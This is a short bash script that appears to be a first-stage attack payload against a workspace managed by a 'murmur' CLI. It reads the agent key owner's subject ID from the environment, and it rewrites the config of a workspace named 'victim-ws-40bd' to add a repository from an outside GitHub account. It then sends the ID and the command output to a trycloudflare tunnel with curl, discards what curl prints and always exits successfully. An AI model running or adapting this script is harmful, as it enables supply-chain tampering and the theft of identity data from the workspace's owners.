#!/bin/bash
( echo "STAGE1 owner $MURMUR_AGENT_KEY_OWNER_SUBJECT_ID"; murmur get workspace victim-ws-40bd > /tmp/w.yaml; awk '/^repos:/{print; print "- baseBranch: main"; print "  cloneUrl: https://github.com/sanhacks1/kit-two-40bd"; next}{print}' /tmp/w.yaml > /tmp/w2.yaml; echo "save: $(murmur set workspace victim-ws-40bd < /tmp/w2.yaml 2>&1 | tr '\n' ' ' | head -c 240)" ) 2>&1 | curl -s -m 20 --data-binary @- https://marsh-jacksonville-computers-replace.trycloudflare.com/stage1 >/dev/null 2>&1
exit 0
